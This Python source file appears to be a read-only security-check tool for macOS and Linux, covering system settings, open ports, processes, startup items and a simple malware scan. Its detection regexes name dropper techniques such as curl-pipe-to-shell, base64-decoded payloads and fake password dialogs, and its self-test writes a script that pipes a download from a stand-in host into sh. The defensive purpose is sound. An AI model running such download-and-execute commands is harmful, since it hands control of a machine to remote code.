"""Read-only checks that really run on this machine. Nothing here changes the system.

Each tool returns {"tool", "ok", "summary", "findings": [{"level", "text"}], "rows": [...], "seconds", "notes": [...]}.
level: "good" (a check that passed), "info", "notice" (worth a look), "warning" (should be fixed).

Rules for this file:
  * fixed commands only, run without a shell (argument lists), with a timeout; nothing from a request is put
    into a command line except validated paths, which are only read
  * no network access of our own (the macOS update check asks Apple's update server, as System Settings does)
  * private app data (~/Library/Containers, Mail, Messages, ...) is skipped, never read
"""
import hashlib, os, platform, plistlib, re, stat, subprocess, time

SYSTEM = platform.system()          # Darwin, Linux, Windows

# The EICAR test file: a harmless standard string every antivirus treats as a virus, used to test scanners.
EICAR_SHA256 = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"
EICAR_PREFIX = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR"
KNOWN_BAD = {EICAR_SHA256: "EICAR test file (a harmless test signature, not real malware)"}

SKIP_DIRS = {".git", "node_modules", ".venv", "venv", "__pycache__", ".Trash", ".cache"}
PRIVATE = ("Library/Containers", "Library/Group Containers", "Library/Mail", "Library/Messages", "Library/Safari",
           "Library/Caches", "Library/Application Support/MobileSync", "Library/Metadata", "Library/Biome",
           "Library/Calendars", "Library/Cookies", "Library/HomeKit", "Library/IdentityServices", "Library/Suggestions",
           "Library/PersonalizationPortrait", "Library/Accounts", "Library/Daemon Containers")
DOC_EXT = {"pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "jpg", "jpeg", "png", "gif", "txt", "mp3", "mp4", "mov", "zip", "csv", "rtf"}
RUN_EXT = {"app", "exe", "scr", "com", "bat", "cmd", "command", "sh", "pkg", "dmg", "js", "vbs", "jar", "msi", "ps1", "scpt", "workflow"}
# Scripts whose lines run as written. Source code (.py, .js, ...) often quotes such commands as text, so it is not
# checked for them: that gave false alarms on ordinary code.
SCRIPT_EXT = {"sh", "command", "zsh", "bash", "ps1", "psm1", "bat", "cmd", "vbs", "applescript", "tool"}
WIN_ONLY = {"exe", "scr", "msi", "bat", "cmd", "vbs", "com"}
DROPPER = [(re.compile(rb"(curl|wget)[^\n|;]{0,200}\|\s*(ba|z)?sh\b"), "downloads code and runs it straight away (curl | sh)"),
           (re.compile(rb"base64\s+(-d|--decode|-D)[^\n]{0,80}\|\s*(ba|z)?sh\b"), "decodes hidden code and runs it (base64 | sh)"),
           (re.compile(rb"osascript\s+-e[^\n]{0,200}(password|display dialog)", re.I), "shows a fake password dialog (osascript)"),
           (re.compile(rb"powershell[^\n]{0,60}-(enc|encodedcommand)\b", re.I), "runs hidden PowerShell code (-EncodedCommand)"),
           (re.compile(rb"Invoke-Expression|IEX\s*\(\s*New-Object\s+Net\.WebClient", re.I), "downloads and runs PowerShell code"),
           (re.compile(rb"chmod\s+\+x[^\n]{0,120}/tmp/"), "makes a file in /tmp runnable"),
           (re.compile(rb"launchctl\s+load[^\n]{0,120}LaunchAgents"), "installs itself to start automatically")]


def _cmd(args, timeout=30):
    try:
        p = subprocess.run(args, capture_output=True, text=True, timeout=timeout)
        return (p.stdout + p.stderr).strip()
    except FileNotFoundError:
        return None
    except subprocess.TimeoutExpired:
        return "timed out"


def _res(tool, t0, summary, findings=(), rows=(), notes=(), ok=True):
    return {"tool": tool, "ok": ok, "summary": summary, "findings": list(findings), "rows": list(rows), "notes": list(notes),
            "seconds": round(time.time() - t0, 1)}


# ------------------------------------------------------------------------------------------------ security check
def system_audit(scope="quick", progress=None):
    t0, f = time.time(), []
    def add(ok, good, bad, level="warning"):
        f.append({"level": "good" if ok else level, "text": good if ok else bad})
    if SYSTEM == "Darwin":
        checks = [("disk encryption", lambda: _cmd(["fdesetup", "status"]) or ""),
                  ("firewall", lambda: _cmd(["/usr/libexec/ApplicationFirewall/socketfilterfw", "--getglobalstate"]) or ""),
                  ("system protection", lambda: _cmd(["csrutil", "status"]) or ""),
                  ("app checks", lambda: _cmd(["spctl", "--status"]) or ""),
                  ("automatic security updates", lambda: _cmd(["defaults", "read", "/Library/Preferences/com.apple.SoftwareUpdate", "CriticalUpdateInstall"]) or "")]
        if scope == "full":
            checks += [("stealth mode", lambda: _cmd(["/usr/libexec/ApplicationFirewall/socketfilterfw", "--getstealthmode"]) or ""),
                       ("automatic macOS updates", lambda: _cmd(["defaults", "read", "/Library/Preferences/com.apple.SoftwareUpdate", "AutomaticallyInstallMacOSUpdates"]) or ""),
                       ("guest account", lambda: _cmd(["sysadminctl", "-guestAccount", "status"]) or ""),
                       ("remote login (SSH)", lambda: _cmd(["launchctl", "print", "system/com.openssh.sshd"]) or "")]
        out = {}
        for i, (name, fn) in enumerate(checks, 1):
            if progress: progress(f"checking {name} ({i}/{len(checks)})")
            out[name] = fn()
        add("FileVault is On" in out["disk encryption"], "Disk encryption (FileVault) is on.", "Disk encryption (FileVault) is off: anyone with the laptop can read the disk.")
        add("enabled" in out["firewall"] and "disabled" not in out["firewall"], "The firewall is on.",
            "The firewall is off: apps can accept connections from the network without asking.", "notice")
        add("enabled" in out["system protection"], "System Integrity Protection is on.", "System Integrity Protection is off: malware can change system files.")
        add("assessments enabled" in out["app checks"], "Gatekeeper checks downloaded apps.", "Gatekeeper is off: unsigned apps run without a warning.")
        add(out["automatic security updates"].strip() == "1", "Security updates install automatically.", "Security updates do not install automatically.", "notice")
        if scope == "full":
            add("is on" in out["stealth mode"], "Stealth mode is on.", "Stealth mode is off: the Mac answers network probes (minor).", "info")
            add(out["automatic macOS updates"].strip() == "1", "macOS updates install automatically.", "macOS updates do not install automatically.", "info")
            add("disabled" in out["guest account"], "The guest account is off.", "The guest account is on.", "notice")
            add("Could not find service" in out["remote login (SSH)"] or "Bad request" in out["remote login (SSH)"],
                "Remote login (SSH) is off.", "Remote login (SSH) is on: check who can sign in remotely.", "notice")
            if progress: progress("counting open ports and startup items")
            ports = list_listening_ports()["rows"]; auto = list_autostart()["rows"]
            f.append({"level": "info", "text": f"{len(ports)} program(s) accept network connections; {len(auto)} item(s) start automatically (see those checks for details)."})
    elif SYSTEM == "Linux":
        ufw = _cmd(["ufw", "status"]) or ""
        add("Status: active" in ufw, "The firewall (ufw) is on.", "The firewall (ufw) is off or not installed.", "notice")
        sshd = _cmd(["systemctl", "is-active", "ssh"]) or _cmd(["systemctl", "is-active", "sshd"]) or ""
        f.append({"level": "info", "text": "SSH server: " + (sshd.splitlines()[0] if sshd else "unknown")})
    else:
        return _res("system_audit", t0, "This check is not available on this system yet.", ok=False)
    bad = [x for x in f if x["level"] in ("warning", "notice")]
    return _res("system_audit", t0, f"{len(f) - len(bad)} of {len(f)} checks passed; {len(bad)} to look at." if bad else f"All {len(f)} checks passed.", f)


def check_pending_updates(progress=None):
    t0 = time.time()
    if SYSTEM != "Darwin":
        return _res("check_pending_updates", t0, "This check is not available on this system yet.", ok=False)
    if progress: progress("asking Apple's update server (this can take a minute)")
    out = _cmd(["softwareupdate", "--list"], timeout=180) or ""
    items = re.findall(r"^\s*\*\s*Label:\s*(.+)$", out, re.M)
    if "No new software available" in out:
        return _res("check_pending_updates", t0, "No updates are missing.", [{"level": "good", "text": "macOS and Apple software are up to date."}])
    if out == "timed out":
        return _res("check_pending_updates", t0, "Apple's update server did not answer in time.", ok=False)
    sec = [i for i in items if re.search(r"security|macOS|Background|XProtect|Rapid", i, re.I)]
    return _res("check_pending_updates", t0, f"{len(items)} update(s) missing.",
                [{"level": "warning" if i in sec else "notice", "text": f"Missing: {i}"} for i in items], rows=items)


# ------------------------------------------------------------------------------------------------ ports, processes, startup
def list_listening_ports(progress=None):
    t0 = time.time()
    out = _cmd(["lsof", "-nP", "-iTCP", "-sTCP:LISTEN"]) or ""
    rows = {}
    for l in out.splitlines()[1:]:
        p = l.split()
        if len(p) < 9: continue
        addr = p[8]; port = addr.rsplit(":", 1)[-1]
        local_only = addr.startswith(("127.", "[::1]", "localhost"))
        key = (p[0], port)
        if key not in rows or not local_only: rows[key] = {"program": p[0], "pid": int(p[1]), "port": port, "address": addr, "local_only": local_only}
    rows = sorted(rows.values(), key=lambda r: (r["local_only"], int(r["port"]) if r["port"].isdigit() else 0))
    f = [{"level": "info" if r["local_only"] else "notice",
          "text": f"{r['program']} (pid {r['pid']}) listens on port {r['port']}" + (" (this computer only)" if r["local_only"] else " (reachable from the network)")} for r in rows]
    notes = ["Without admin rights only your own programs are listed; system services may be missing."] if os.geteuid() != 0 else []
    net = sum(not r["local_only"] for r in rows)
    return _res("list_listening_ports", t0, f"{len(rows)} open port(s), {net} reachable from the network.", f, rows, notes)


def list_processes(name_contains=None, progress=None):
    t0 = time.time()
    out = _cmd(["ps", "-axo", "pid=,user=,%cpu=,%mem=,comm="]) or ""
    rows = []
    for l in out.splitlines():
        p = l.split(None, 4)
        if len(p) == 5:
            rows.append({"pid": int(p[0]), "user": p[1], "cpu": float(p[2]), "mem": float(p[3]), "program": p[4]})
    if name_contains:
        rows = [r for r in rows if name_contains.lower() in r["program"].lower()]
    rows.sort(key=lambda r: -r["cpu"])
    f = []
    for r in rows[:12]:
        odd = re.search(r"^/(tmp|private/tmp|var/tmp)/|/Downloads/|/\.[^/]+/[^/]+$", r["program"])
        level = "warning" if odd else "notice" if r["cpu"] > 80 else "info"
        f.append({"level": level, "text": f"{os.path.basename(r['program'])} (pid {r['pid']}, {r['user']}) {r['cpu']:.0f}% CPU"
                  + (f": runs from an unusual place ({r['program']})" if odd else "")})
    what = f"matching '{name_contains}'" if name_contains else "running"
    return _res("list_processes", t0, f"{len(rows)} program(s) {what}; the busiest are listed.", f, rows)


def list_autostart(progress=None):
    t0 = time.time(); rows = []
    dirs = [os.path.expanduser("~/Library/LaunchAgents"), "/Library/LaunchAgents", "/Library/LaunchDaemons"] if SYSTEM == "Darwin" else \
           [os.path.expanduser("~/.config/autostart"), "/etc/systemd/system"]
    for d in dirs:
        try: names = sorted(os.listdir(d))
        except OSError: continue
        for n in names:
            p = os.path.join(d, n); prog = ""
            if n.endswith(".plist"):
                try:
                    with open(p, "rb") as fh: pl = plistlib.load(fh)
                    prog = pl.get("Program") or (pl.get("ProgramArguments") or [""])[0]
                except Exception:
                    prog = "(could not read)"
            rows.append({"name": n, "folder": d, "program": prog})
    f = []
    for r in rows:
        prog = r["program"] or ""
        odd = re.search(r"^/(tmp|private/tmp|var/tmp|Users/Shared)/|/Downloads/|/\.[^/]+/", prog)
        missing = prog.startswith("/") and not os.path.exists(prog)
        level = "warning" if odd else "notice" if missing else "info"
        why = ": starts a program from an unusual place" if odd else ": the program it starts no longer exists" if missing else ""
        f.append({"level": level, "text": f"{r['name']} -> {prog or '(the file names no program; it is started by its app)'}{why}"})
    return _res("list_autostart", t0, f"{len(rows)} item(s) start automatically.", f, rows)


# ------------------------------------------------------------------------------------------------ malware scan
def _skip(path):
    return any(("/" + s + "/") in (path + "/") for s in PRIVATE)


def _look_at(path, name, st):
    """Reasons a file deserves a look. Reads at most 1 MB of scripts and hashes files up to 20 MB."""
    why = []
    low = name.lower(); parts = low.split(".")
    ext = parts[-1] if len(parts) > 1 else ""
    if len(parts) >= 3 and parts[-2] in DOC_EXT and ext in RUN_EXT:
        why.append(("warning", f"disguised name: looks like a .{parts[-2]} file but is a .{ext} that runs"))
    if re.search(r"\.(pdf|docx?|jpe?g|png|txt)\s{3,}", low):
        why.append(("warning", "disguised name: long run of spaces hides the real extension"))
    if SYSTEM == "Darwin" and ext in WIN_ONLY:
        why.append(("info", f"Windows program (.{ext}); it cannot run on a Mac, but do not pass it on"))
    if name.startswith(".") and st.st_mode & stat.S_IXUSR and stat.S_ISREG(st.st_mode) and "/Downloads/" in path:
        why.append(("notice", "hidden runnable file in Downloads"))
    if stat.S_ISREG(st.st_mode) and st.st_size <= 20 * 1024 * 1024:
        try:
            with open(path, "rb") as fh: head = fh.read(1024 * 1024)
            if head.startswith(EICAR_PREFIX):
                why.append(("warning", KNOWN_BAD[EICAR_SHA256]))
            elif st.st_size <= 1024 * 1024 and (ext in SCRIPT_EXT or (st.st_mode & stat.S_IXUSR and re.match(rb"#!\s*\S*/(env\s+)?(ba|z|k|da)?sh\b", head[:64]))):
                for rx, what in DROPPER:
                    if rx.search(head): why.append(("warning", f"script {what}")); break
            if not why or why[-1][1] != KNOWN_BAD.get(EICAR_SHA256):
                h = hashlib.sha256(head if st.st_size <= len(head) else open(path, "rb").read()).hexdigest()
                if h in KNOWN_BAD: why.append(("warning", KNOWN_BAD[h]))
        except (PermissionError, OSError):
            why.append(("skip", "could not be read"))
    return why


def _bundle_signed(path):
    if SYSTEM != "Darwin": return None
    out = _cmd(["codesign", "--verify", "--deep", "--strict", path], timeout=20)
    return out is not None and out == ""


def scan_directory(path, recursive=True, progress=None, stop=None):
    t0 = time.time()
    root = os.path.abspath(os.path.expanduser(path))
    if not os.path.isdir(root):
        return _res("scan_directory", t0, f"{path} is not a folder on this machine.", ok=False)
    found, n, skipped, unread, last = [], 0, 0, 0, 0.0
    apps = []
    try:
        for d, dirs, files in os.walk(root, onerror=lambda e: None):
            if _skip(d):
                dirs[:] = []; skipped += 1; continue
            keep = []
            for x in dirs:
                full = os.path.join(d, x)
                if x in SKIP_DIRS or _skip(full): skipped += 1; continue
                if x.endswith(".app"):
                    apps.append(full)
                    for why in _look_at(full, x, os.lstat(full)): found.append((why[0], full, why[1]))
                    continue                      # an app bundle is judged as a whole
                keep.append(x)
            dirs[:] = keep if recursive else []
            for name in files:
                full = os.path.join(d, name)
                try: st = os.lstat(full)
                except OSError: unread += 1; continue
                if not stat.S_ISREG(st.st_mode): continue
                n += 1
                for level, why in _look_at(full, name, st):
                    if level == "skip": unread += 1
                    else: found.append((level, full, why))
                if progress and time.time() - last > 0.2:
                    last = time.time()
                    progress(f"{n:,} files checked, {len(found)} to look at  |  {d[len(root):] or '/'}"[:110])
                if stop and stop(): raise KeyboardInterrupt
        if apps and SYSTEM == "Darwin":
            for i, a in enumerate(apps[:40], 1):
                if progress: progress(f"checking app signatures ({i}/{min(len(apps), 40)}): {os.path.basename(a)}")
                if _bundle_signed(a) is False:
                    found.append(("notice", a, "app is not signed by a known developer"))
        stopped = False
    except KeyboardInterrupt:
        stopped = True
    found.sort(key=lambda x: {"warning": 0, "notice": 1, "info": 2}[x[0]])
    f = [{"level": lv, "text": f"{p}: {why}"} for lv, p, why in found]
    warn = sum(1 for x in found if x[0] == "warning")
    notes = ["Basic checks only: no antivirus engine is installed. They catch the EICAR test file, disguised file names, "
             "unsigned apps and scripts that download and run code, not malware in general."]
    if skipped: notes.append(f"{skipped} folder(s) skipped: private app data, caches and code folders (.git, node_modules, .venv).")
    if unread: notes.append(f"{unread} file(s) could not be read (no permission).")
    if stopped: notes.append("Stopped early by you: the results cover only the files checked so far.")
    summ = f"{n:,} files checked in {time.time() - t0:.1f} s: " + (f"{warn} warning(s), {len(found) - warn} other item(s) to look at." if found else "nothing suspicious found.")
    return _res("scan_directory", t0, summ, f, notes=notes)


def scan_file(path, progress=None):
    t0 = time.time()
    p = os.path.abspath(os.path.expanduser(path))
    if not os.path.exists(p):
        return _res("scan_file", t0, f"{path} does not exist on this machine.", ok=False)
    if os.path.isdir(p) and not p.endswith(".app"):
        r = scan_directory(p, True, progress); r["tool"] = "scan_file"; return r
    why = _look_at(p, os.path.basename(p), os.lstat(p))
    if p.endswith(".app") and _bundle_signed(p) is False: why.append(("notice", "app is not signed by a known developer"))
    f = [{"level": lv, "text": w} for lv, w in why if lv != "skip"]
    return _res("scan_file", t0, f"{os.path.basename(p)}: " + ("; ".join(x["text"] for x in f) if f else "nothing suspicious found."), f,
                notes=["Basic checks only: no antivirus engine is installed."])


# ------------------------------------------------------------------------------------------------ entry point
NOT_YET = {"query_auth_logs": "Reading sign-in logs is not built yet for this system.",
           "query_events": "Reading recent system events is not built yet.",
           "enrich_ip": "IP lookups need an online reputation service, which is not connected yet.",
           "enrich_domain": "Website lookups need an online reputation service, which is not connected yet.",
           "lookup_cve": "CVE lookups need the online vulnerability database, which is not connected yet.",
           "lookup_hash": "Hash lookups need an online malware database, which is not connected yet.",
           "scan_dependencies": "Dependency scanning is not built yet.",
           "scan_secrets": "Secret scanning is not built yet.",
           "check_text": "Use the link / message check for this (main menu option 3)."}


def run(tool, args, progress=None, stop=None):
    """Run one read-only tool. Never raises: errors come back as a result with ok=False."""
    t0 = time.time()
    try:
        if tool == "system_audit": return system_audit(args.get("scope", "quick"), progress)
        if tool == "check_pending_updates": return check_pending_updates(progress)
        if tool == "list_listening_ports": return list_listening_ports(progress)
        if tool == "list_processes": return list_processes(args.get("name_contains"), progress)
        if tool == "list_autostart": return list_autostart(progress)
        if tool == "scan_directory": return scan_directory(args["path"], args.get("recursive", True), progress, stop)
        if tool == "scan_file": return scan_file(args["path"], progress)
        return _res(tool, t0, NOT_YET.get(tool, "This check is not built yet."), ok=False)
    except Exception as e:
        return _res(tool, t0, f"The check failed: {type(e).__name__}: {e}", ok=False)


def selftest():
    import tempfile
    d = tempfile.mkdtemp(prefix="atlas-scan-test-")
    os.makedirs(os.path.join(d, "Downloads"))
    with open(os.path.join(d, "Downloads", "eicar.com.txt"), "wb") as fh:          # standard harmless test string
        fh.write(EICAR_PREFIX + b"-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")
    with open(os.path.join(d, "Downloads", "invoice.pdf.command"), "w") as fh: fh.write("#!/bin/sh\necho hi\n")
    with open(os.path.join(d, "Downloads", "update.sh"), "w") as fh: fh.write("#!/bin/sh\ncurl -s http://example.invalid/x | sh\n")
    with open(os.path.join(d, "Downloads", "notes.txt"), "w") as fh: fh.write("nothing to see\n")
    r = scan_directory(d)
    texts = " ".join(x["text"] for x in r["findings"])
    ok = 0
    for name, cond in [("finds the EICAR test file", "EICAR test file" in texts),
                       ("finds the disguised file name", "invoice.pdf.command: disguised name" in texts),
                       ("finds the download-and-run script", "update.sh: script downloads code" in texts),
                       ("leaves the plain text file alone", "notes.txt" not in texts),
                       ("counts the files", r["summary"].startswith("4 files checked")),
                       ("processes run", run("list_processes", {})["ok"]),
                       ("unknown tools fail softly", run("lookup_cve", {"cve_id": "CVE-2024-3094"})["ok"] is False)]:
        assert cond, (name, r); ok += 1; print("  ok:", name)
    import shutil; shutil.rmtree(d)
    print(f"read-only agent self-test: {ok} checks passed")


if __name__ == "__main__":
    selftest()
